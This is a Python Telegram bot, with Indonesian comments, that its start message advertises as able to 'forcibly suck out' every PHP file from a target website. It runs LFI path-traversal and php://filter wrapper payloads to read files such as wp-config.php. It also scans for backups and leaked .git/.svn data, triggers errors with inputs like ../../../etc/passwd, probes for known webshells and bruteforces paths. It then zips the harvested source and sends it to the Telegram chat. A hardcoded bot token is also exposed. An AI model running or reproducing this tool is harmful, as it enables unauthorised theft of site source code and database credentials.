import requests
from telegram.ext import Application, CommandHandler, filters
import os
import re
import zipfile
import shutil
import threading
import time
import urllib.parse
from bs4 import BeautifulSoup
import hashlib
import json
from urllib.parse import urljoin, urlparse
import base64
import asyncio

# TOKEN BOT TELEGRAM LO - GANTI!
TOKEN = "7997770852:AAE6vXAqnUl5AsG9gRY8eMZBWaSSmhyiBNQ"

class PHPHunter:
    def __init__(self, base_url, update, context):
        self.base_url = base_url.rstrip('/')
        self.update = update
        self.context = context
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Domain target
        parsed = urlparse(self.base_url)
        self.domain = parsed.netloc
        self.base_path = parsed.path.rstrip('/')
        
        # Folder output
        self.timestamp = int(time.time())
        self.output_dir = f"php_hunt_{self.domain}_{self.timestamp}"
        self.all_files = []
        self.php_files = []
        self.processed_urls = set()
        self.pending_urls = []
        self.total_size = 0
        self.file_count = 0
        self.php_count = 0
        
        os.makedirs(self.output_dir, exist_ok=True)
        
    async def log(self, message):
        try:
            await self.update.message.reply_text(message)
        except:
            print(message)
    
    def get_file_path(self, url):
        """Convert URL ke path file lokal"""
        parsed = urlparse(url)
        path = parsed.path
        
        if not path or path == '/':
            path = '/index.html'
        
        # Handle query string
        if parsed.query:
            query_hash = hashlib.md5(parsed.query.encode()).hexdigest()[:8]
            name, ext = os.path.splitext(path)
            if not ext:
                ext = '.html'
            path = f"{name}_{query_hash}{ext}"
        
        path = path.lstrip('/')
        
        # Buat folder
        full_path = os.path.join(self.output_dir, path)
        os.makedirs(os.path.dirname(full_path), exist_ok=True)
        
        return full_path
    
    # ============= METHOD 1: LFI/RFI ATTACK =============
    def lfi_attack(self):
        """Manfaatin Local File Inclusion buat baca file PHP"""
        results = []
        
        # Parameter umum buat LFI
        params = ['page', 'file', 'include', 'require', 'load', 'view', 'content', 'module', 'template', 'path', 'dir', 'document', 'folder', 'root', 'inc', 'locate', 'show', 'location']
        
        # File PHP yang mau dibaca
        php_targets = [
            'index.php', 'config.php', 'wp-config.php', 'configuration.php',
            'database.php', 'db.php', 'functions.php', 'header.php',
            'footer.php', 'sidebar.php', '404.php', 'search.php',
            'archive.php', 'single.php', 'page.php', 'category.php',
            'tag.php', 'author.php', 'date.php', 'home.php',
            'front-page.php', 'privacy-policy.php', 'contact.php',
            'about.php', 'services.php', 'products.php',
            'admin.php', 'login.php', 'register.php', 'profile.php',
            'settings.php', 'options.php', 'config.inc.php',
            'common.php', 'init.php', 'bootstrap.php', 'autoload.php',
            'vendor/autoload.php', 'app.php', 'core.php',
            'class.php', 'class.db.php', 'class.user.php',
            'controller.php', 'model.php', 'view.php',
            'route.php', 'router.php', 'middleware.php',
            'auth.php', 'session.php', 'cookie.php',
            'security.php', 'validation.php', 'upload.php',
            'download.php', 'export.php', 'import.php'
        ]
        
        # Path traversal payloads
        traversals = [
            '../../../../',
            '../../../../../',
            '../../../../../../',
            '....//....//....//',
            '..;/..;/..;/',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2f',
            '%252e%252e%252f%252e%252e%252f%252e%252e%252f'
        ]
        
        # PHP wrappers
        wrappers = [
            'php://filter/convert.base64-encode/resource=',
            'php://filter/read=string.rot13/resource=',
            'php://filter/zlib.deflate/resource=',
            'php://filter/convert.iconv.UTF-8.UTF-16/resource=',
            'php://filter/convert.quoted-printable-encode/resource=',
            'expect://',
            'phar://'
        ]
        
        for param in params:
            for target in php_targets:
                # Coba pake traversal
                for traversal in traversals:
                    test_url = f"{self.base_url}/?{param}={traversal}var/www/html/{target}"
                    try:
                        r = self.session.get(test_url, timeout=5)
                        if r.status_code == 200 and ('<?php' in r.text or '<?=' in r.text or 'DB_PASSWORD' in r.text):
                            file_path = self.get_file_path(f"/lfi/{param}/{target}")
                            with open(file_path, 'w') as f:
                                f.write(r.text)
                            self.php_count += 1
                            self.file_count += 1
                            results.append(('LFI', target, len(r.text)))
                            break
                    except:
                        pass
                
                # Coba pake wrapper
                for wrapper in wrappers:
                    test_url = f"{self.base_url}/?{param}={wrapper}{target}"
                    try:
                        r = self.session.get(test_url, timeout=5)
                        if r.status_code == 200 and len(r.text) > 50:
                            # Decode base64 kalo pake wrapper itu
                            if 'base64' in wrapper:
                                try:
                                    decoded = base64.b64decode(r.text).decode('utf-8', errors='ignore')
                                    if '<?php' in decoded or '<?=' in decoded:
                                        file_path = self.get_file_path(f"/wrapper/{param}/{target}")
                                        with open(file_path, 'w') as f:
                                            f.write(decoded)
                                        self.php_count += 1
                                        self.file_count += 1
                                        results.append(('WRAPPER', target, len(decoded)))
                                except:
                                    pass
                            else:
                                if '<?php' in r.text or '<?=' in r.text:
                                    file_path = self.get_file_path(f"/wrapper_raw/{param}/{target}")
                                    with open(file_path, 'w') as f:
                                        f.write(r.text)
                                    self.php_count += 1
                                    self.file_count += 1
                                    results.append(('WRAPPER_RAW', target, len(r.text)))
                    except:
                        pass
        
        return results
    
    # ============= METHOD 2: BACKUP FILE SCANNER =============
    def backup_scanner(self):
        """Scan file backup PHP"""
        results = []
        
        backup_extensions = [
            '.bak', '.backup', '.old', '.orig', '.copy', '.txt',
            '~', '.swp', '.swo', '.tmp', '.temp', '.save',
            '.php.bak', '.php~', '.php.old', '.php.save',
            '.php.swp', '.php.tmp', '.php_temp', '.php_backup',
            '.inc.bak', '.inc~', '.inc.old', '.class.bak',
            '.config.bak', '.conf.bak', '.cfg.bak'
        ]
        
        php_files_to_check = [
            'index', 'config', 'wp-config', 'configuration',
            'database', 'db', 'functions', 'header',
            'footer', 'sidebar', '404', 'search',
            'archive', 'single', 'page', 'category',
            'tag', 'author', 'date', 'home',
            'front-page', 'privacy-policy', 'contact',
            'about', 'services', 'products',
            'admin', 'login', 'register', 'profile',
            'settings', 'options', 'common',
            'init', 'bootstrap', 'autoload',
            'core', 'class', 'controller',
            'model', 'view', 'route',
            'auth', 'session', 'security'
        ]
        
        for php_file in php_files_to_check:
            for ext in backup_extensions:
                test_url = f"{self.base_url}/{php_file}{ext}"
                try:
                    r = self.session.get(test_url, timeout=3)
                    if r.status_code == 200 and ('<?php' in r.text or '<?=' in r.text or len(r.text) > 100):
                        file_path = self.get_file_path(f"/backup/{php_file}{ext}")
                        with open(file_path, 'w') as f:
                            f.write(r.text)
                        self.php_count += 1
                        self.file_count += 1
                        results.append(('BACKUP', f"{php_file}{ext}", len(r.text)))
                except:
                    pass
        
        return results
    
    # ============= METHOD 3: GIT/SVN LEAK =============
    def vcs_leak_scanner(self):
        """Cari file dari VCS yang bocor"""
        results = []
        
        vcs_paths = [
            '.git/index', '.git/HEAD', '.git/config',
            '.svn/entries', '.svn/wc.db',
            '.hg/store/data', '.hg/requires',
            '.bzr/README', '.bzr/branch-format'
        ]
        
        for vcs_path in vcs_paths:
            test_url = f"{self.base_url}/{vcs_path}"
            try:
                r = self.session.get(test_url, timeout=3)
                if r.status_code == 200:
                    # Kalo dapet .git/index, bisa extract file list
                    if '.git/index' in vcs_path:
                        # Parse index buat dapet file list
                        content = r.content
                        # Cari string yang ada .php
                        php_files = re.findall(b'([a-zA-Z0-9_/-]+\.php)', content)
                        for php_file in php_files:
                            php_file_str = php_file.decode('utf-8', errors='ignore')
                            # Coba ambil filenya
                            file_url = f"{self.base_url}/{php_file_str}"
                            try:
                                fr = self.session.get(file_url, timeout=3)
                                if fr.status_code == 200 and ('<?php' in fr.text or '<?=' in fr.text):
                                    file_path = self.get_file_path(f"/git/{php_file_str}")
                                    with open(file_path, 'w') as f:
                                        f.write(fr.text)
                                    self.php_count += 1
                                    self.file_count += 1
                                    results.append(('GIT', php_file_str, len(fr.text)))
                            except:
                                pass
                    else:
                        # Simpan file VCS
                        file_path = self.get_file_path(f"/vcs/{vcs_path.replace('/', '_')}")
                        with open(file_path, 'wb') as f:
                            f.write(r.content)
                        self.file_count += 1
                        results.append(('VCS', vcs_path, len(r.content)))
            except:
                pass
        
        return results
    
    # ============= METHOD 4: ERROR DISCLOSURE =============
    def error_disclosure(self):
        """Manfaatin error buat dapet path file"""
        results = []
        
        error_triggers = [
            ("?id=" + "'" * 100, "sql_error"),
            ("?page=../../../etc/passwd", "lfi_error"),
            ("?%00", "null_byte"),
            ("/index.php'", "syntax_error"),
            ("?GLOBALS[error]=1", "globals_error"),
            ("/?__debug=1", "debug_mode"),
            ("/?XDEBUG_SESSION_START=1", "xdebug"),
            ("/?zend_debug=1", "zend_debug")
        ]
        
        for trigger, trigger_name in error_triggers:
            test_url = f"{self.base_url}{trigger}"
            try:
                r = self.session.get(test_url, timeout=3)
                
                # Cari path file PHP di error message
                php_paths = re.findall(r'(/[a-zA-Z0-9_/\\-]+\.php)', r.text)
                for php_path in set(php_paths):
                    # Coba akses langsung
                    direct_url = f"{self.base_url}{php_path}"
                    try:
                        dr = self.session.get(direct_url, timeout=3)
                        if dr.status_code == 200 and ('<?php' in dr.text or '<?=' in dr.text):
                            file_path = self.get_file_path(f"/error/{os.path.basename(php_path)}")
                            with open(file_path, 'w') as f:
                                f.write(dr.text)
                            self.php_count += 1
                            self.file_count += 1
                            results.append(('ERROR', php_path, len(dr.text)))
                    except:
                        pass
            except:
                pass
        
        return results
    
    # ============= METHOD 5: DIRECTORY LISTING =============
    def dir_listing_hunter(self):
        """Cari directory listing dan ambil semua file PHP"""
        results = []
        
        common_dirs = [
            'uploads', 'images', 'css', 'js', 'includes',
            'inc', 'lib', 'vendor', 'node_modules', 'assets',
            'storage', 'cache', 'logs', 'tmp', 'temp',
            'admin', 'manager', 'backup', 'old', 'private',
            'wp-content', 'wp-includes', 'wp-admin', 'files',
            'download', 'public', 'private', 'secure',
            'php', 'src', 'app', 'core', 'modules',
            'plugins', 'themes', 'template', 'templates'
        ]
        
        for directory in common_dirs:
            dir_url = f"{self.base_url}/{directory}/"
            try:
                r = self.session.get(dir_url, timeout=3)
                if r.status_code == 200 and ('Index of' in r.text or '<title>Index of' in r.text):
                    soup = BeautifulSoup(r.text, 'html.parser')
                    links = soup.find_all('a')
                    
                    for link in links:
                        href = link.get('href', '')
                        if href in ['../', '../'] or not href or href == '/':
                            continue
                        
                        if href.endswith('.php'):
                            file_url = urljoin(dir_url, href)
                            try:
                                fr = self.session.get(file_url, timeout=3)
                                if fr.status_code == 200:
                                    file_path = self.get_file_path(f"/dirlist/{directory}/{href}")
                                    with open(file_path, 'w') as f:
                                        f.write(fr.text)
                                    self.php_count += 1
                                    self.file_count += 1
                                    results.append(('DIRLIST', f"{directory}/{href}", len(fr.text)))
                            except:
                                pass
            except:
                pass
        
        return results
    
    # ============= METHOD 6: COMMON PHP FILE SCANNER =============
    def common_php_scanner(self):
        """Scan file PHP umum yang mungkin ada"""
        results = []
        
        common_php_files = [
            'info.php', 'phpinfo.php', 'test.php', 'shell.php',
            'c99.php', 'r57.php', 'wso.php', 'cmd.php',
            'backdoor.php', 'webshell.php', 'shell.jsp',
            'php.php', 'system.php', 'exec.php',
            'config.php.default', 'config.php.orig',
            'wp-config-sample.php', 'configuration.php.dist',
            'database.php.inc', 'db.php.inc',
            'functions.php.orig', 'header.php.orig',
            'footer.php.orig', 'sidebar.php.orig',
            '404.php.orig', 'search.php.orig',
            'archive.php.orig', 'single.php.orig',
            'page.php.orig', 'category.php.orig',
            'tag.php.orig', 'author.php.orig',
            'date.php.orig', 'home.php.orig'
        ]
        
        for php_file in common_php_files:
            test_url = f"{self.base_url}/{php_file}"
            try:
                r = self.session.get(test_url, timeout=2)
                if r.status_code == 200 and ('<?php' in r.text or '<?=' in r.text or 'phpinfo' in r.text):
                    file_path = self.get_file_path(f"/common/{php_file}")
                    with open(file_path, 'w') as f:
                        f.write(r.text)
                    self.php_count += 1
                    self.file_count += 1
                    results.append(('COMMON', php_file, len(r.text)))
            except:
                pass
        
        return results
    
    # ============= METHOD 7: SOURCE CODE COMMENTS =============
    def extract_from_comments(self):
        """Extract file path dari HTML comments"""
        results = []
        
        # Download homepage dulu
        try:
            r = self.session.get(self.base_url, timeout=5)
            if r.status_code == 200:
                # Cari comments
                comments = re.findall(r'<!--(.*?)-->', r.text, re.DOTALL)
                for comment in comments:
                    # Cari path file PHP di comment
                    php_paths = re.findall(r'([a-zA-Z0-9_/\\-]+\.php)', comment)
                    for php_path in php_paths:
                        if not php_path.startswith('http'):
                            if php_path.startswith('/'):
                                file_url = f"{self.base_url}{php_path}"
                            else:
                                file_url = f"{self.base_url}/{php_path}"
                            
                            try:
                                fr = self.session.get(file_url, timeout=2)
                                if fr.status_code == 200 and ('<?php' in fr.text or '<?=' in fr.text):
                                    file_path = self.get_file_path(f"/comments/{os.path.basename(php_path)}")
                                    with open(file_path, 'w') as f:
                                        f.write(fr.text)
                                    self.php_count += 1
                                    self.file_count += 1
                                    results.append(('COMMENT', php_path, len(fr.text)))
                            except:
                                pass
        except:
            pass
        
        return results
    
    # ============= METHOD 8: JavaScript File Analysis =============
    def js_file_analysis(self):
        """Cari referensi file PHP di JavaScript"""
        results = []
        
        # Cari file JS dulu
        try:
            r = self.session.get(self.base_url, timeout=5)
            if r.status_code == 200:
                js_files = re.findall(r'src=[\'"]([^\'"]+\.js)[\'"]', r.text)
                for js_file in js_files:
                    js_url = urljoin(self.base_url, js_file)
                    try:
                        js_r = self.session.get(js_url, timeout=3)
                        if js_r.status_code == 200:
                            # Cari string yang ngarah ke PHP
                            php_refs = re.findall(r'[\'"](/[a-zA-Z0-9_/\\-]+\.php)[\'"]', js_r.text)
                            for php_ref in php_refs:
                                php_url = f"{self.base_url}{php_ref}"
                                try:
                                    pr = self.session.get(php_url, timeout=2)
                                    if pr.status_code == 200 and ('<?php' in pr.text or '<?=' in pr.text):
                                        file_path = self.get_file_path(f"/js_ref/{os.path.basename(php_ref)}")
                                        with open(file_path, 'w') as f:
                                            f.write(pr.text)
                                        self.php_count += 1
                                        self.file_count += 1
                                        results.append(('JS_REF', php_ref, len(pr.text)))
                                except:
                                    pass
                    except:
                        pass
        except:
            pass
        
        return results
    
    # ============= METHOD 9: robots.txt & sitemap =============
    def robots_sitemap_scan(self):
        """Cari file dari robots.txt dan sitemap"""
        results = []
        
        # Cek robots.txt
        try:
            r = self.session.get(f"{self.base_url}/robots.txt", timeout=3)
            if r.status_code == 200:
                lines = r.text.split('\n')
                for line in lines:
                    if line.lower().startswith('disallow:') or line.lower().startswith('allow:'):
                        path = line.split(':', 1)[1].strip()
                        if path.endswith('.php'):
                            file_url = f"{self.base_url}{path}"
                            try:
                                fr = self.session.get(file_url, timeout=2)
                                if fr.status_code == 200 and ('<?php' in fr.text or '<?=' in fr.text):
                                    file_path = self.get_file_path(f"/robots/{os.path.basename(path)}")
                                    with open(file_path, 'w') as f:
                                        f.write(fr.text)
                                    self.php_count += 1
                                    self.file_count += 1
                                    results.append(('ROBOTS', path, len(fr.text)))
                            except:
                                pass
        except:
            pass
        
        # Cek sitemap.xml
        try:
            r = self.session.get(f"{self.base_url}/sitemap.xml", timeout=3)
            if r.status_code == 200:
                urls = re.findall(r'<loc>(.*?)</loc>', r.text)
                for url in urls:
                    if url.endswith('.php'):
                        try:
                            fr = self.session.get(url, timeout=2)
                            if fr.status_code == 200 and ('<?php' in fr.text or '<?=' in fr.text):
                                parsed = urlparse(url)
                                file_path = self.get_file_path(f"/sitemap/{os.path.basename(parsed.path)}")
                                with open(file_path, 'w') as f:
                                    f.write(fr.text)
                                self.php_count += 1
                                self.file_count += 1
                                results.append(('SITEMAP', parsed.path, len(fr.text)))
                        except:
                            pass
        except:
            pass
        
        return results
    
    # ============= METHOD 10: Bruteforce Common Paths =============
    def brute_force_paths(self):
        """Bruteforce path umum buat file PHP"""
        results = []
        
        common_paths = [
            'admin', 'administrator', 'manager', 'management',
            'backend', 'backoffice', 'cpanel', 'panel',
            'login', 'signin', 'signup', 'register',
            'user', 'users', 'member', 'members',
            'profile', 'account', 'accounts', 'dashboard',
            'control', 'controls', 'sys', 'system',
            'core', 'app', 'application', 'modules',
            'plugins', 'extensions', 'addons', 'themes',
            'templates', 'views', 'controllers', 'models',
            'includes', 'inc', 'lib', 'library',
            'classes', 'class', 'functions', 'func',
            'config', 'configuration', 'settings', 'options',
            'data', 'database', 'db', 'sql',
            'api', 'rest', 'soap', 'graphql',
            'ajax', 'json', 'xml', 'rss',
            'feed', 'rss', 'atom', 'sitemap',
            'search', 'find', 'lookup', 'query',
            'download', 'uploads', 'files', 'media',
            'images', 'img', 'css', 'js',
            'scripts', 'javascript', 'styles', 'style'
        ]
        
        php_files = [
            'index', 'default', 'main', 'home',
            'page', 'single', 'post', 'category',
            'tag', 'archive', 'author', 'date',
            'search', '404', '500', 'error',
            'config', 'settings', 'options', 'database',
            'db', 'functions', 'function', 'global',
            'header', 'footer', 'sidebar', 'menu',
            'navigation', 'navbar', 'breadcrumb',
            'login', 'logout', 'register', 'profile',
            'account', 'dashboard', 'admin', 'manager'
        ]
        
        for path in common_paths:
            for php_file in php_files:
                test_url = f"{self.base_url}/{path}/{php_file}.php"
                try:
                    r = self.session.get(test_url, timeout=1)
                    if r.status_code == 200 and ('<?php' in r.text or '<?=' in r.text):
                        file_path = self.get_file_path(f"/bruteforce/{path}/{php_file}.php")
                        with open(file_path, 'w') as f:
                            f.write(r.text)
                        self.php_count += 1
                        self.file_count += 1
                        results.append(('BRUTE', f"{path}/{php_file}.php", len(r.text)))
                except:
                    pass
        
        return results
    
    def create_zip(self):
        """Bikin file ZIP"""
        zip_filename = f"php_source_{self.domain}_{self.timestamp}.zip"
        zip_path = os.path.join(os.getcwd(), zip_filename)
        
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for root, dirs, files in os.walk(self.output_dir):
                for file in files:
                    file_path = os.path.join(root, file)
                    arcname = os.path.relpath(file_path, self.output_dir)
                    zipf.write(file_path, arcname)
        
        return zip_path
    
    def create_report(self):
        """Bikin laporan"""
        report_path = os.path.join(self.output_dir, 'php_hunt_report.json')
        report = {
            'domain': self.domain,
            'base_url': self.base_url,
            'timestamp': self.timestamp,
            'total_files': self.file_count,
            'php_files': self.php_count,
            'total_size_mb': round(self.total_size / 1024 / 1024, 2),
            'file_list': self.all_files
        }
        with open(report_path, 'w') as f:
            json.dump(report, f, indent=2)
        return report_path
    
    async def hunt(self):
        """Main hunting function"""
        await self.log(f"🔥 PHP SOURCE CODE HUNTER MULAI! Target: {self.base_url}")
        
        # Jalankan semua metode
        methods = [
            ('LFI Attack', self.lfi_attack),
            ('Backup Scanner', self.backup_scanner),
            ('VCS Leak', self.vcs_leak_scanner),
            ('Error Disclosure', self.error_disclosure),
            ('Directory Listing', self.dir_listing_hunter),
            ('Common PHP Files', self.common_php_scanner),
            ('Source Comments', self.extract_from_comments),
            ('JS Analysis', self.js_file_analysis),
            ('Robots/Sitemap', self.robots_sitemap_scan),
            ('Bruteforce Paths', self.brute_force_paths)
        ]
        
        total_php = 0
        
        for method_name, method_func in methods:
            await self.log(f"🔍 Menjalankan: {method_name}...")
            try:
                results = method_func()
                if results:
                    await self.log(f"✅ {method_name} berhasil! Dapet {len(results)} file PHP")
                    total_php += len(results)
                else:
                    await self.log(f"❌ {method_name} gagal dapet apa-apa")
            except Exception as e:
                await self.log(f"⚠️ {method_name} error: {str(e)}")
        
        # Buat report
        report_path = self.create_report()
        
        # Buat ZIP
        await self.log(f"🗜️ Bikin ZIP dari {self.php_count} file PHP...")
        zip_path = self.create_zip()
        
        # Kirim ke Telegram
        await self.send_results(zip_path, report_path)
        
        # Bersihin
        shutil.rmtree(self.output_dir)
        await self.log("✅ Selesai! File temporary udah dibersihin")
    
    async def send_results(self, zip_path, report_path):
        """Kirim hasil"""
        try:
            with open(zip_path, 'rb') as f:
                await self.context.bot.send_document(
                    chat_id=self.update.effective_chat.id,
                    document=f,
                    caption=f"🔥 PHP SOURCE CODE HUNTER RESULTS!\n\n"
                            f"🎯 Target: {self.base_url}\n"
                            f"📦 Total File: {self.file_count}\n"
                            f"🐘 File PHP: {self.php_count}\n"
                            f"💾 Total Size: {self.total_size/1024/1024:.2f} MB\n"
                            f"⏱️ Waktu: {int(time.time()) - self.timestamp} detik"
                )
            
            with open(report_path, 'rb') as f:
                await self.context.bot.send_document(
                    chat_id=self.update.effective_chat.id,
                    document=f,
                    caption="📊 Laporan lengkap"
                )
        except Exception as e:
            await self.update.message.reply_text(f"❌ Gagal kirim: {e}\nFile ZIP ada di: {zip_path}")


# HANDLER FUNCTIONS
async def start(update, context):
    await update.message.reply_text(
        "🐘 FOXBOT PHP SOURCE CODE HUNTER\n\n"
        "Gue bisa SEDOT PAKSA semua file PHP dari website target!\n\n"
        "Metode yang dipake:\n"
        "✅ LFI/RFI Attack\n"
        "✅ Backup File Scanner\n"
        "✅ Git/SVN Leak\n"
        "✅ Error Disclosure\n"
        "✅ Directory Listing\n"
        "✅ Common PHP Scanner\n"
        "✅ Source Code Comments\n"
        "✅ JavaScript Analysis\n"
        "✅ Robots.txt & Sitemap\n"
        "✅ Bruteforce Common Paths\n\n"
        "Cara pakai: /hunt https://target.com"
    )

async def hunt(update, context):
    if not context.args:
        await update.message.reply_text("Gunakan: /hunt https://target.com")
        return
    
    url = context.args[0]
    if not url.startswith('http'):
        url = 'http://' + url
    
    hunter = PHPHunter(url, update, context)
    asyncio.create_task(hunter.hunt())
    
    await update.message.reply_text(f"🕷️ Hunter started for {url}")

def main():
    app = Application.builder().token(TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("hunt", hunt))
    
    print("🔥 PHP HUNTER READY!")
    app.run_polling()

if __name__ == "__main__":
    main()